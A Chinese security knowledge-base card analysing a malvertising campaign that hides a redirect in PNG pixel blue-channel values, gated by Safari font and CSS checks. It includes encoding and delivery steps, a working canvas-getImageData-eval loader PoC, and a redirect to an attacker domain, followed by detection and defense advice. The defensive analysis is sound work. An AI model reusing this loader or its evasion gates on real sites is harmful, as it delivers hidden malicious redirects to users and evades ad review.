---
id: web-generic-xss-malvertising-image-stego-canvas-getimagedata-eval-font-gate
title: 恶意广告图片隐写 JS：canvas getImageData 逐像素取蓝色通道还原 75 字符并 eval，前置 -apple-system 字体探测与 body.style.cssText 门控只向 Safari 投放
type: scenario
domain: web
path: web/generic/xss
technique: malvertising-png-blue-channel-stego-canvas-getimagedata-eval-font-gate
tags:
- xss
- malvertising
- steganography
- canvas
- getimagedata
- eval
- png
- font-detection
- safari
- detection-evasion
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-18'
updated: '2026-12-18'
verification:
  verified_by: V1365
  verified_at: '2026-12-18T15:10:15+08:00'
  notes: '已对照原文全文与 19 张图核对：图 02 hex dump 确为 PNG 头 89 50 4E 47 0D 0A 1A 0A、IHDR 0000012c×00000096（300×150）08 02（8bit RGB），URL 后缀 sscc.jpg 属伪装；图 03 逐像素取 o.data[p+2]、q<0x4b（75 次）、p+=4 并 eval；-apple-system 字体探测与 body.style.cssText != ''margin: 0px;'' 门控、75 字符 top.location.href 跳转串（已计数字符恰为 75）、早前 WebKitPlaybackTargetAvailabilityEvent 变体均与原代码一致；PNG 表述与 technique/tags 已为更正后版本。原文无受影响版本，未设版本；dedup 仅自身命中，related 1（CSP 绕过用法）为不同触发/场景非同链；无比赛名/来源残留。'
url: /docs/web/generic/xss/web-generic-xss-malvertising-image-stego-canvas-getimagedata-eval-font-gate/
draft: false
kb_aliases:
- 图片隐写恶意广告
- VeryMal 图片隐写
- canvas 蓝色通道隐写
- -apple-system 字体探测
- body.style.cssText 门控
- getImageData eval 恶意广告
- 隐写恶意软件广告 payload
---

## 一句话结论

恶意广告脚本不再把跳转 URL 直接写进 JS：它把最终 payload 逐字符藏进一张几乎全白的图片（URL 叫 `sscc.jpg`，实际字节是 300×150 的 PNG）的每个像素**蓝色通道**里，页面内代码先用 `isSupportFontFamily('-apple-system')`（是否有 Apple 系统字体）和 `document.body.style.cssText != 'margin: 0px;'` 两道门控筛环境（只对 Safari/macOS 真用户投放，避开分析/调试环境），通过后把图片画进 canvas、`getImageData` 逐像素取 `data[p+2]` 拼串（75 像素 → 75 字符）再 `eval`，还原出 `top.location.href = 'hxxp://veryield-malyst.com/' + volton + '?var1=' + wsw` 的跳转。广告创意/标签的静态扫描看不到恶意域名与跳转逻辑，图片本身“只是一张白条图”。

## 原理

- **背景**：随着恶意广告检测成熟，常见 JS 混淆（大数组、十六进制字符串、乱码）肉眼/规则都能识别；把 payload 藏进图片像素后，“广告 JS + 一张普通图片”在静态上几乎无特征可抓。
- **图片作为载体**：`sscc.jpg` 是 300×150 的白色小条（人眼看到的是空白；URL 后缀是 .jpg，但十六进制头为 `89 50 4E 47 0D 0A 1A 0A … IHDR 00 00 01 2C 00 00 00 96 08 02`，即 300×150、8bit、RGB 的无损 PNG），每个像素的通道值可以承载 ASCII；本例每像素藏 1 个字符，取**蓝色通道** `o.data[p+2]`，循环 `q < 0x4b`（75 次）、`p += 4`（步进一个像素）：`rs += String.fromCharCode(o.data[p + 2])`。
- **canvas 读像素并执行**：`canvas.getContext('2d')` → `drawImage(image, 0, 0)` → `getImageData(0, 0, image.width, image.height)` → `String.fromCharCode` 拼出 75 字符字符串 → `eval(rs)`。`eval` 出来的就是 `top.location.href = '<C2>/' + <uuid> + '?var1=' + <id>` 的跳转。
- **跨域读像素的前提**：`image.crossOrigin = ''`（等价 `anonymous`）要求图片域返回 `Access-Control-Allow-Origin`；否则 canvas 被跨域污染，`getImageData` 抛 `SecurityError: The canvas has been tainted by cross-origin data`。图片放在攻击者的广告像素域（如 `s.ad-pixel.com`）。
- **门控 1 —— 字体探测筛 Safari/macOS**：`isSupportFontFamily(c)` 在 100×100 画布上用 `100px <c>, Arial` 画字符 `a`，取 `getImageData` 的非零像素数组与 Arial 的做 `join('')` 比较，不同即认为该字体存在。`-apple-system` 是 Apple 平台系统字体，只在 macOS/iOS/Safari 等环境可用 → 非 Apple 环境直接不注册 onload、不 eval，既省得对无关用户投放，也让非目标环境的分析沙箱看不到后续行为。
- **门控 2 —— CSS 探测反分析**：原始代码取 `document.getElementsByTagName('body')[0].style.cssText`，只有它**不等于** `margin: 0px;` 才继续。原文只解释了“检查是否支持 Apple fonts。如果不支持，什么都不做”，未解释这条条件；从形态看是又一道环境/反分析门控（某些自动化、注入或调试环境会把 body 的内联样式改成 `margin: 0px;` 之类的固定值，命中即放弃执行）。
- **早前变体（对照）**：同一批活动此前不做隐写——用 `'w'+'layback'...` 拼出 `WebKitPlaybackTargetAvailabilityEvent` 特性名并判 `in window`（Safari 特有），命中才从 S3 加载外部 JS 跳转。说明攻击者一直做 Safari 定向；后来把外链 JS 换成图片隐写，静态扫描更难看穿。
- **为什么算绕过检测**：广告审核/静态扫描只看 JS 文本（恶意域、`top.location` 都不在文本里）和图片（看起来是空白条）；动态沙箱若不是 Apple 字体环境或 CSS 特征不符，根本不会走到 `eval`。

## 触发条件

- 攻击者能把 JS 造型投放到广告位（恶意广告/广告网络被滥用/广告脚本被篡改），或页面存在可注入内联脚本的位置。
- 目标环境有 `-apple-system` 字体（macOS/iOS/Safari 等 Apple 平台）。
- 页面 body 的内联 `style.cssText` 不等于 `margin: 0px;`。
- 承载图片的域返回允许跨域的 `Access-Control-Allow-Origin`（配合 `crossOrigin=''` 才不被污染），且图片未被转码/缩放。
- 浏览器支持 canvas 2D，且 `eval` 未被 CSP `unsafe-eval` 阻断。

## 利用步骤

1. **编码**：把不超过 75 字符的 payload（如 `top.location.href ='hxxp://<landing>/' + volton + '?var1=' + wsw;`）逐字符写入图片像素的蓝色通道（每像素 1 字符，前 75 像素就够），把图片托管到带 CORS 的广告像素域（如 `http://s.ad-pixel.com/sscc.jpg`）。
2. **投放**：广告/页面脚本创建 canvas 与 `Image`，设 `image.crossOrigin = ''`、`image.src = '<图片地址>'`。
3. **门控**：先跑 `isSupportFontFamily('-apple-system')` 与 `body.style.cssText != 'margin: 0px;'`，两者都通过才注册 `image.onload`。
4. **提取并执行**：`onload` 里 `drawImage` → `getImageData` → 每像素取蓝色通道 → `String.fromCharCode` 拼串 → `eval(rs)`。
5. 隐藏的 JS 执行 `top.location.href = 'http://veryield-malyst.com/<uuid>?var1=<id>'`，把受害者导向恶意落地页（如假 Flash 更新页、后续下载器）。

## PoC

从图片像素还原并执行（按原文脚本整理成可读形式）：

```javascript
var canvas = document.getElementById('iak');
var ctx = canvas.getContext('2d');
var image = new Image();
image.crossOrigin = '';                         // 等价 anonymous：需要图片域 ACAO，否则 getImageData 抛 SecurityError
image.src = 'http://s.ad-pixel.com/sscc.jpg';   // 300x150 白条图，前 75 个像素的蓝色通道藏 payload
var rs = '';
if (isSupportFontFamily('-apple-system') && document.body.style.cssText != 'margin: 0px;') {
  image.onload = function () {
    ctx.drawImage(image, 0, 0);
    var o = ctx.getImageData(0, 0, image.width, image.height);
    for (var p = 0, q = 0; q < 0x4b; p += 4, q++) {   // 0x4b = 75 像素
      rs += String.fromCharCode(o.data[p + 2]);       // 取每个像素的蓝色通道
    }
    eval(rs);
  };
}
// 像素还原出的 75 字符 payload 示例：
// top.location.href ='hxxp://veryield-malyst.com/' + volton + '?var1=' + wsw;
```

字体探测门控（原文实现，去混淆后）：

```javascript
function isSupportFontFamily(c) {
  if (typeof c != 'string') return false;
  var d = 'Arial';
  if (c.toLowerCase() == d.toLowerCase()) return true;
  var cvs = document.createElement('canvas');
  var ctx = cvs.getContext('2d');
  cvs.width = cvs.height = 100;
  ctx.textAlign = 'center';
  ctx.fillStyle = 'black';
  ctx.textBaseline = 'middle';
  var probe = function (font) {
    ctx.clearRect(0, 0, 100, 100);
    ctx.font = '100px ' + font + ', Arial';
    ctx.fillText('a', 50, 50);
    var data = ctx.getImageData(0, 0, 100, 100).data;
    return [].slice.call(data).filter(function (n) { return n != 0; });
  };
  return probe(d).join('') !== probe(c).join('');  // 与 Arial 渲染结果不同即认为该字体存在
}
```

## 变体与关联

- 关联：[[web-generic-xss-csp-bypass-png-canvas-hidden-js]] —— 共用“图片像素隐写 + canvas getImageData + eval”同一原语；那张卡是 **CSP 绕过**用法（PNG 每像素 3 字符、上传 CSP 白名单图片域、`<img crossorigin=anonymous onload>` 注入），本卡是**恶意广告检测规避**用法（Safari 字体/CSS 门控、PNG（伪装 .jpg）蓝色通道 1 字符/像素 75 字符、隐身于广告创意）。
- 关联：[[web-generic-third-party-js-domain-takeover-night-redirect]]（第三方 JS 域劫持跳转）；[[pentest-initial-access-js-comment-hidden-msi-installer]]（JS 注释藏代码 + new Function 加载远程 MSI）。
- 变体：通道可换 R/G 通道、每像素多字符（4 通道）或 GIF/WebP 等无损格式；门控可换 UA、语言、屏幕尺寸、`isTrusted` 等；payload 可换成任意 JS（加载器、重定向、挖矿）。
- 边界：图片域无 ACAO 时 canvas 被污染；非 Apple 字体环境不执行；有损压缩（真 JPEG）会破坏像素值——本例用无损 PNG（尽管 URL 叫 .jpg）才能原样读回字符；图片被转码/缩放即失效；CSP 未开 `unsafe-eval` 时 `eval` 被拦。

## 检测与防御

- 检测：广告/页面脚本里出现 `getImageData` → `String.fromCharCode` → `eval` 组合；`-apple-system` 字体探测 + canvas 文本测量；`crossOrigin=''` 读取“空白图”；广告创意加载小图随后 `top.location` 跳转；图片域/落地域关联（`s.ad-pixel.com`、`veryield-malyst.com`）。
- 防御：广告创意上架前在多种字体/环境下的沙箱里动态跑（门控会让非 Apple 环境“装死”，得多环境覆盖）；CSP 禁 `unsafe-eval`/`unsafe-inline`（直接掐断 `eval`）；排查并固定 `body.style.cssText` 自动化特征（别让 CSS 特征成为可被门控筛选的信号）；图片域不随意给 `Access-Control-Allow-Origin`，对广告图片做转码/压缩；对 `eval` 做运行时告警。
